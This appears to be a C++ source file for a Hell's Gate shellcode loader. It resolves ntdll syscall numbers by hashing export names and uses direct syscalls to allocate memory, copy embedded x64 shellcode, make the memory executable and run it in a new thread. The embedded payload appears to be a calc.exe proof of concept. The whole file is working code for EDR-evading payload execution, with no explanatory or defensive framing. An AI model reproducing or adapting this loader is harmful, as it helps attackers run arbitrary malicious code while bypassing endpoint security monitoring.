#include "hellsgate.h"

PTEB RtlGetThreadEnvironmentBlock() {
#if _WIN64
    return reinterpret_cast<PTEB>(__readgsqword(0x30));
#else
    return reinterpret_cast<PTEB>(__readfsdword(0x18));
#endif
}

BOOL GetImageExportDirectory(PVOID pModuleBase, PIMAGE_EXPORT_DIRECTORY* ppImageExportDirectory) {
	// Read DOS Header
	auto pImageDosHeader = reinterpret_cast<PIMAGE_DOS_HEADER>(pModuleBase);
	if (pImageDosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
		return FALSE; 
	}
	// Jump to NT Headers
	auto pImageNtHeaders = reinterpret_cast<PIMAGE_NT_HEADERS>(
		reinterpret_cast<PBYTE>(pModuleBase) + pImageDosHeader->e_lfanew
		);
	if (pImageNtHeaders->Signature != IMAGE_NT_SIGNATURE) {
		return FALSE; 
	}
	// Get the Export Directory from the Data Directory
	auto& exportDir = pImageNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
	*ppImageExportDirectory = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(
		reinterpret_cast<PBYTE>(pModuleBase) + exportDir.VirtualAddress
		);
	return TRUE;
}

DWORD64 djb2(PBYTE str) {
	DWORD64 dwHash = 0x7734773477347734;
	for (SIZE_T i = 0; str[i] != '\0'; i++) {
		dwHash = ((dwHash << 0x05) + dwHash) + str[i];
	}
	return dwHash;
}

BOOL GetVxTableEntry(PVOID pModuleBase, PIMAGE_EXPORT_DIRECTORY pImageExportDirectory, PVX_TABLE_ENTRY pVxTableEntry) {
	PDWORD pdwAddressOfFunctions = (PDWORD)((PBYTE)pModuleBase + pImageExportDirectory->AddressOfFunctions);
	PDWORD pdwAddressOfNames = (PDWORD)((PBYTE)pModuleBase + pImageExportDirectory->AddressOfNames);
	PWORD pwAddressOfNameOrdinals = (PWORD)((PBYTE)pModuleBase + pImageExportDirectory->AddressOfNameOrdinals);

	for (WORD cx = 0; cx < pImageExportDirectory->NumberOfNames; cx++) {
		PCHAR pczFunctionName = (PCHAR)((PBYTE)pModuleBase + pdwAddressOfNames[cx]);
		PVOID pFunctionAddress = (PBYTE)pModuleBase + pdwAddressOfFunctions[pwAddressOfNameOrdinals[cx]];

		if (djb2((PBYTE)pczFunctionName) == pVxTableEntry->dwHash) {
			pVxTableEntry->pAddress = pFunctionAddress;

			if (*((PBYTE)pFunctionAddress + 3) == 0xb8) {
				BYTE high = *((PBYTE)pFunctionAddress + 5);
				BYTE low = *((PBYTE)pFunctionAddress + 4);
				pVxTableEntry->wSystemCall = (high << 8) | low;
				break;
			}
		}
	}

	return TRUE;
}	

BOOL Payload(PVX_TABLE pVxTable) {
    NTSTATUS status = 0;

    unsigned char shellcode[] = 
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xcd\x64\x9f\x68\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";


    SIZE_T sShellcodeSize = sizeof(shellcode);

    // NtAllocateVirtualMemory 
    PVOID pBaseAddress = NULL;
    SIZE_T sRegionSize = sShellcodeSize;

    HellsGate(pVxTable->NtAllocateVirtualMemory.wSystemCall);
    status = HellDescent(
        (HANDLE)-1,         
        &pBaseAddress,     
        0,                  
        &sRegionSize,     
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );
    if (status != 0) return FALSE;

    // Copy shellcode 
    memcpy(pBaseAddress, shellcode, sShellcodeSize);

    // NtProtectVirtualMemory (RW → RX) 
    ULONG ulOldProtect = 0;

    HellsGate(pVxTable->NtProtectVirtualMemory.wSystemCall);
    status = HellDescent(
        (HANDLE)-1,          
        &pBaseAddress,        
        &sRegionSize,        
        PAGE_EXECUTE_READ,    
        &ulOldProtect         
    );
    if (status != 0) return FALSE;

    // NtCreateThreadEx 
    HANDLE hThread = NULL;

    HellsGate(pVxTable->NtCreateThreadEx.wSystemCall);
    status = HellDescent(
        &hThread,            
        THREAD_ALL_ACCESS,   
        NULL,              
        (HANDLE)-1,          
        pBaseAddress,        
        NULL,               
        FALSE,                
        0,             
        0,               
        0,             
        NULL             
    );
    if (status != 0) return FALSE;

    // NtWaitForSingleObject 
    HellsGate(pVxTable->NtWaitForSingleObject.wSystemCall);
    status = HellDescent(
        hThread,              // Handle
        FALSE,                // Alertable
        NULL                  // Timeout 
    );

    return TRUE;
}